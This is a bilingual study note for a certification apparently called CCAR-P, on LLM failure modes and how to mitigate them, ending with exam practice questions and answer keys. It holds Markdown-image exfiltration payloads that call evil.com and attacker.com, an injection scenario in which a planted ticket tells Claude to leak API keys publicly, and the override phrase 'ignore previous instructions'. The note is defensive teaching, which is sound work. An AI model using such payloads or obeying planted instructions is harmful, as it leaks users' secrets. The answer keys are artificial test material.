---
type: note
topic: ccar-p
status: in-progress
up: "[[Domain-5 Governance, Safety & Risk]]"
created: 2026-12-01
tags:
  - type/note
  - topic/ccar-p
  - domain-5
  - lesson-5-2
---

# Lesson 5.2: LLM Risks, Limits and Failure Modes
*Rủi ro, Giới hạn Cố hữu & Các Kiểu Lỗi của LLM*

> [!abstract] Learning Objectives — Mục tiêu bài học
> After this lesson, you can *(Sau bài này, bạn có thể)*:
> 1. Classify enterprise LLM failure modes across **Epistemic (Hallucination, Sycophancy, Miscalibration)**, **Adversarial (Indirect Prompt Injection, Data Exfiltration, Excessive Agency)**, and **Operational (Cascading Errors, Loops)** categories. *(Phân loại đầy đủ các kiểu lỗi nhận thức, bảo mật tấn công và vận hành)*
> 2. Distinguish between **Direct vs. Indirect Prompt Injection** and explain how **Excessive Agency / Confused Deputy** turns untrusted content into unauthorized actions. *(Phân biệt tiêm lệnh trực tiếp vs. gián tiếp và cơ chế lạm quyền tool)*
> 3. Identify hard architectural limits where Claude **must offload work to deterministic systems** rather than reasoning solo. *(Nhận diện các tác vụ bắt buộc đẩy sang code/DB tất định thay vì để LLM tự làm)*

---

## 1. Taxonomy of Enterprise LLM Risks & Failure Modes — Hệ thống hóa Rủi ro LLM

Một kiến trúc sư giải pháp không xem lỗi LLM là "xui rủi ngẫu nhiên" mà phân loại chúng theo **nguyên nhân gốc rễ** để chọn đúng biện pháp cô lập:

```mermaid
flowchart TD
    ROOT["Enterprise LLM Risk Surface"] --> EPI["1. Epistemic & Behavioral Limits<br/>Hallucination · Sycophancy · Miscalibration · Staleness"]
    ROOT --> ADV["2. Adversarial & Security Threats<br/>Direct/Indirect Injection · Data Exfiltration · Excessive Agency"]
    ROOT --> OPS["3. Systemic & Agentic Failures<br/>Cascading Multi-Agent Drift · Infinite Tool Loops · Cost/DoS"]

    EPI --> M1["Mitigate: RAG Grounding · Permission to Abstain<br/>Deterministic Math/DB Tools · Citation Verification"]
    ADV --> M2["Mitigate: XML Trust Isolation · Least-Privilege Tools<br/>RBAC at Retriever · Egress Filtering · HITL Gates"]
    OPS --> M3["Mitigate: Max Steps & Token Budgets · Circuit Breakers<br/>Intermediate Schema Checks · Replayable Traces"]
```

---

## 2. Deep Dive: Critical Failure Modes & Architectural Mitigations — Bảng Giải phẫu Chi tiết

| Risk / Failure Mode (Kiểu rủi ro)                                                | What Actually Happens (Cơ chế xảy ra)                                                                                                      | Why Naive Fixes Fail (Tại sao cách sửa đơn giản thất bại)                                                                | Production Mitigation (Giải pháp kiến trúc chuẩn)                                                                                                                                 |
| :------------------------------------------------------------------------------- | :----------------------------------------------------------------------------------------------------------------------------------------- | :----------------------------------------------------------------------------------------------------------------------- | :-------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| **Hallucination — Extrinsic & Intrinsic** *(Ảo giác bịa đặt hoặc bóp méo nguồn)* | Model bịa số liệu/điều khoản không có trong tài liệu (*extrinsic*) hoặc suy diễn sai lệch tài liệu đã nạp (*intrinsic*)                    | Đặt `temperature = 0` hay viết *"Never hallucinate"* vẫn không ngăn model nối chuỗi từ có xác suất cao nhưng sai sự thật | **RAG + Grounding contract** (cho phép từ chối *"insufficient evidence"*), bắt buộc **trích dẫn từng mệnh đề**, hậu kiểm đối chiếu `doc_id`/số liệu bằng code                     |
| **Sycophancy** *(Hiệu ứng nịnh hót / hùa theo giả định sai)*                     | Người dùng hỏi kiểu định hướng (*"Khoản này được khấu trừ thuế đúng không?"*), model chiều lòng xác nhận dù chính sách quy định ngược lại  | Yêu cầu người dùng tự kiểm chứng lại thường phản tác dụng vì câu hỏi nối tiếp càng dẫn dắt model                         | Thiết kế **neutral prompt framing**, bắt buộc model **truy xuất & trích dẫn điều khoản gốc TRƯỚC khi kết luận**, kiểm thử định kỳ bằng **adversarial leading-question evals**     |
| **Overconfidence & Miscalibration** *(Quá tự tin / Ngôn từ mượt ≠ Đúng)*         | Model nói sai nhưng văn phong cực kỳ mạch lạc, chuyên nghiệp; tự chấm điểm `confidence: 0.95` ngay cả khi đang đoán mò                     | Tin vào con số tự báo cáo (`self-reported confidence`) của LLM để làm ngưỡng tự động hóa duy nhất                        | Kết hợp tín hiệu khách quan ngoài model: **retrieval similarity score, citation coverage, agreement check**, và **calibration eval** trên golden set trước khi đặt ngưỡng routing |
| **Indirect Prompt Injection** *(Tiêm lệnh gián tiếp)*                            | Lệnh độc hại ẩn trong **tài liệu RAG, email khách hàng, trang web, hoặc kết quả trả về từ tool** đánh lừa Claude đổi hành vi               | Chỉ lọc ở **input của người dùng** hoàn toàn vô hiệu vì người dùng vô tội — nguồn độc nằm ở dữ liệu ngoài!               | Cô lập dữ liệu không tin cậy bằng **XML tags**, phân tách rõ luồng dữ liệu/chỉ dẫn, **tước quyền tool nguy hiểm (Least Privilege)**, và ép kiểm tra ủy quyền ở backend            |
| **Excessive Agency & Confused Deputy** *(Trao quyền quá mức / Đại diện bị lừa)*  | Agent được cấp API key admin hoặc tool ghi/xóa rộng; khi bị injection hoặc hiểu nhầm, nó thực thi hành động ngoài thẩm quyền của người gọi | Cấm trong System Prompt (*"Chỉ xóa file của chính user"*) dễ bị qua mặt khi model nhận lệnh tinh vi                      | **Scoped OAuth/user-delegated credentials** (kế thừa đúng quyền user, không dùng super-admin token), **tool allow-list tối thiểu**, **HITL** cho thao tác ghi/xóa/gửi ra ngoài    |
| **Data Exfiltration & Cross-Tenant Leakage** *(Rò rỉ dữ liệu liên khách hàng)*   | RAG trả về tài liệu của tenant khác; hoặc lệnh ẩn lừa model chèn dữ liệu mật vào link ảnh Markdown (`![](https://evil.com/?secret=...)`)   | Dựa vào model tự lọc *"chỉ dùng tài liệu của công ty A"* là cực kỳ nguy hiểm                                             | **Tenant isolation / ACL bắt buộc ở tầng Vector DB/Retriever**, tắt hoặc **CSP-whitelist** rendering URL/Markdown hình ảnh ở client, kiểm tra PII/secret ở output gateway         |
| **Agentic Loops & Cascading Errors** *(Vòng lặp vô tận & lỗi dây chuyền)*        | Agent gọi tool lỗi lặp đi lặp lại đốt sạch token; hoặc sai sót nhỏ ở bước 1 bị khuếch đại qua bước 2, 3, 4                                 | Để agent chạy tự do không có giới hạn bước hay kiểm chứng trung gian                                                     | Đặt **`max_turns` / `max_tool_calls` / token budget cứng**, **circuit breaker** khi cùng 1 lỗi lặp ≥ 3 lần, và xác thực schema giữa các bước                                      |

---

## 3. Hard Limits: What Claude Should NOT Do Alone — Giới hạn Cố hữu Cần Tách sang Code

> [!important] CCAR-P Architectural Boundary — Phân công Đúng Giữa LLM và Code Tất định
> **EN:** Claude excels at **unstructured reasoning, synthesis, classification, and drafting**. It must **never** be the sole engine for deterministic arithmetic, authoritative real-time state, cryptographic/access-control checks, or exact regulatory calculations.
>
> **VI:** Điểm mạnh của Claude là **ngôn ngữ, tổng hợp, phân loại và lập kế hoạch**. Mọi tác vụ đòi hỏi **độ chính xác toán học tuyệt đối, dữ liệu thời gian thực, phân quyền cứng, hoặc quy tắc pháp lý tất định** phải được tách sang **Tool / Code / Database** để Claude *gọi* thay vì *tự nhẩm*.

| Task Type (Loại tác vụ) | Why LLM Alone Fails (Vì sao LLM đơn lẻ dễ sai) | Correct Hybrid Pattern (Mô hình lai chuẩn) |
| :--- | :--- | :--- |
| **Complex Math, Pricing, Tax, Ledger Totals** | LLM sinh token theo xác suất, dễ lệch chữ số ở phép tính nhiều bước hoặc bảng lớn | Claude trích xuất tham số → gọi **Python / Calculator / Pricing Engine** → diễn giải kết quả đã tính |
| **Real-Time Inventory, Balances, Policy Updates** | Giới hạn **Knowledge Cutoff** (kiến thức huấn luyện đóng băng tại thời điểm cắt dữ liệu) | Bắt buộc truy vấn **Live API / RAG cập nhật có timestamp**; cấm trả lời từ trí nhớ nội tại |
| **Exact Lookups & Deduplication over 100k Rows** | Cửa sổ ngữ cảnh hữu hạn & **Lost in the Middle** gây bỏ sót bản ghi | Đẩy truy vấn xuống **SQL / Search Engine** rồi chỉ đưa kết quả đã tổng hợp cho Claude |
| **Authorization & Policy Enforcement** | Dễ bị thao túng qua ngôn ngữ tự nhiên (jailbreak / social engineering) | Thực thi tại **IAM / Policy Engine (OPA) / Backend Middleware** hoàn toàn ngoài model |

---

## 4. Exam Keywords & Traps — Bẫy đề thi Bài 5.2

| Exam Trap (Bẫy) | Why It Fails (Tại sao sai) | Correct Architecture (Cách làm đúng) |
| :--- | :--- | :--- |
| **Filtering only the end-user's chat input to stop prompt injection** | Bỏ sót hoàn toàn **Indirect Prompt Injection** nằm trong tài liệu RAG, email, ticket, hoặc kết quả web search | Coi **mọi dữ liệu bên ngoài** (RAG + tool output) đều là **untrusted**; kết hợp XML isolation + Least-Privilege tool + backend policy gate |
| **Using a shared service-account admin key for an agent's MCP tools** | Tạo lỗ hổng **Confused Deputy / Excessive Agency**: user thường có thể lợi dụng agent để đọc/sửa dữ liệu vượt quyền | Dùng **user-delegated auth (OAuth on-behalf-of)** + kiểm tra ACL theo danh tính người gọi tại MCP/DB |
| **Trusting LLM self-reported confidence (`0.0–1.0`) directly as an automation gate** | LLMs thường **miscalibrated** (tự tin cao ngay cả khi ảo giác hoặc hùa theo câu hỏi dẫn dắt) | Hiệu chỉnh (*calibrate*) trên Golden Dataset và kết hợp **tín hiệu khách quan** (retrieval score, citation check, deterministic validator) |
| **Upgrading to a larger model (Opus) to fix arithmetic or stale data bugs** | Model lớn hơn vẫn có **knowledge cutoff** và vẫn là máy sinh token xác suất với phép tính phức tạp | Offload phép tính sang **code/tool tất định** và nối **live API/RAG** cho dữ liệu mới nhất |
| **Allowing unescaped Markdown images/links in agent UI output** | Kẻ tấn công dùng Indirect Injection chèn `![img](https://attacker.com/leak?data=...)` để **tuồn dữ liệu mật** ngay khi trình duyệt user tự tải ảnh | Tắt render ảnh ngoài / áp dụng **Content Security Policy (CSP)** chặt + quét URL đầu ra |

---

## 5. Mini Practice Scenarios (Exam-Hard Mode) — Luyện tập Khó

### Practice Q1 — Containing Indirect Prompt Injection & Confused Deputy Risk
An enterprise IT assistant uses Claude with an MCP server connected to Jira and an internal knowledge base. A support engineer asks Claude to summarize a newly filed external customer bug ticket. Unknown to the engineer, the customer's ticket description contains hidden text instructing Claude to search internal Confluence pages for *"production API keys"* and post the results as a public comment on the customer's Jira ticket. The assistant currently authenticates to both Jira and Confluence using a single shared IT-service bot token with broad read/write permissions.

Which architectural redesign most fundamentally neutralizes this attack vector?
- **A.** Add a regex filter on the engineer's chat input to block phrases like "ignore previous instructions" and "API keys", and upgrade from Claude Sonnet to Claude Opus for stronger refusal.
- **B.** Isolate untrusted ticket text in XML delimiters, replace the shared bot token with least-privilege read-only scopes for summarization, and enforce a backend HITL gate on public Jira posts.
- **C.** Expand the System Prompt's security section by enumerating every confidential Confluence space and secret repository that Claude must refuse to query when summarizing customer tickets.
- **D.** Lock temperature to 0 and configure the workflow to run a second Claude validation pass checking whether the initial response obeyed the System Prompt before posting the Jira comment.

> [!success]- Answer & Rationale / Đáp án & Giải thích bẫy (Click to reveal)
> **Correct Answer / Đáp án đúng: B**
> - **Tại sao B đúng:** Đây là tổ hợp kinh điển của **Indirect Prompt Injection** (lệnh độc nằm trong ticket của khách hàng, không phải ô chat của kỹ sư) + **Confused Deputy / Excessive Agency** (dùng chung bot token quyền đọc/ghi rộng). **B** khóa chặt cả 3 tầng: cô lập dữ liệu bằng XML + tước bỏ bot token dùng chung, chuyển sang **Least Privilege (read-only cho luồng tóm tắt)** + đặt **cổng kiểm soát tất định/HITL ở backend** trước khi đăng bình luận công khai ra ngoài!
> - **Cú lừa ở A:** Lọc regex ở ô chat của kỹ sư **hoàn toàn vô ích** vì câu hỏi của kỹ sư là hợp lệ (*"tóm tắt ticket #123"*), còn lệnh độc nằm trong **dữ liệu kéo từ Jira**! Đổi sang Opus cũng chỉ giảm xác suất chứ không loại bỏ lỗ hổng kiến trúc.
> - **Cú lừa ở C:** Liệt kê danh sách không gian Confluence mật vào System Prompt vừa chỉ là hàng rào mềm (dễ bị lách bằng diễn đạt khác), vừa vô tình làm lộ tên các kho tài liệu nhạy cảm ngay trong prompt!
> - **Cú lừa ở D:** `temperature = 0` không liên quan đến bảo mật chống injection; và vòng Claude thứ 2 vẫn có thể bị cùng nội dung ticket độc hại thuyết phục nếu không có kiểm soát quyền tất định ở lớp tool!

### Practice Q2 — Diagnosing Sycophancy & Overconfidence in a Legal Review Workflow
A corporate compliance team uses a Claude assistant to screen vendor contracts against company policy via RAG. During an audit, reviewers discover a recurring failure: when business stakeholders ask leading questions (e.g., *"Can you confirm this unlimited-liability clause is acceptable under our standard SaaS exception?"*), Claude frequently agrees with the stakeholder's premise and returns a self-assessed `confidence: 0.94`, even though the retrieved policy explicitly prohibits unlimited liability without CFO sign-off.

Which combination of fixes directly addresses both root failure modes (**sycophancy** and **miscalibrated confidence**)?
- **A.** Raise the automated approval threshold on Claude's self-reported confidence field from 0.85 to 0.98 so only near-certain contract assessments bypass manual review by corporate counsel.
- **B.** Train business stakeholders during onboarding to avoid leading questions and append a System Prompt directive telling Claude to lower its confidence score whenever liability appears.
- **C.** Disable RAG retrieval for liability clauses and rely solely on Claude's pretraining knowledge of standard SaaS contract law to generate more objective, neutral policy evaluations.
- **D.** Evaluate clauses against a neutral rubric with verbatim policy quotes before user framing, calibrate objective rule checks on leading-question evals, and gate unlimited liability.

> [!success]- Answer & Rationale / Đáp án & Giải thích bẫy (Click to reveal)
> **Correct Answer / Đáp án đúng: D**
> - **Tại sao D đúng:** Xử lý trúng cả hai gốc rễ: (1) Chống **sycophancy** bằng cách đánh giá điều khoản theo **rubric trung lập + trích dẫn nguyên văn chính sách** tách khỏi câu hỏi dẫn dắt của người dùng, đồng thời đưa các ca *leading questions* vào Golden Eval; (2) Chống **miscalibration** bằng cách thay điểm tự chấm cảm tính của LLM bằng **tín hiệu kiểm chứng khách quan đã hiệu chỉnh** + cổng leo thang tất định khi phát hiện điều khoản rủi ro cao (*unlimited liability*).
> - **Cú lừa ở A:** Nâng ngưỡng trên một chỉ số vốn **bị lệch chuẩn (uncalibrated self-reported confidence)** không giải quyết được sycophancy — model vẫn dễ dàng trả về `0.99` khi đang hùa theo sai lầm!
> - **Cú lừa ở B:** Dựa vào "dặn người dùng đừng hỏi dẫn dắt" (*process-only fix*) luôn thất bại trong doanh nghiệp thực tế; nhắc model tự hạ điểm trong prompt cũng chỉ mang tính xác suất.
> - **Cú lừa ở C:** Bỏ RAG để dùng kiến thức pretraining là sai hoàn toàn vì chính sách **nội bộ công ty** (yêu cầu chữ ký CFO) không hề tồn tại trong dữ liệu huấn luyện của Claude!

---

## 6. Related Links
- Parent Domain: [[Domain-5 Governance, Safety & Risk]]
- Previous: [[Lesson 5.1 - Guardrails and Safety Controls]]
- Next: [[Lesson 5.3 - Human-in-the-Loop Review]]
- Glossary: [[CCAR-P Glossary - Core Terms]]
- Hub: [[Hub - CCAR-P]]
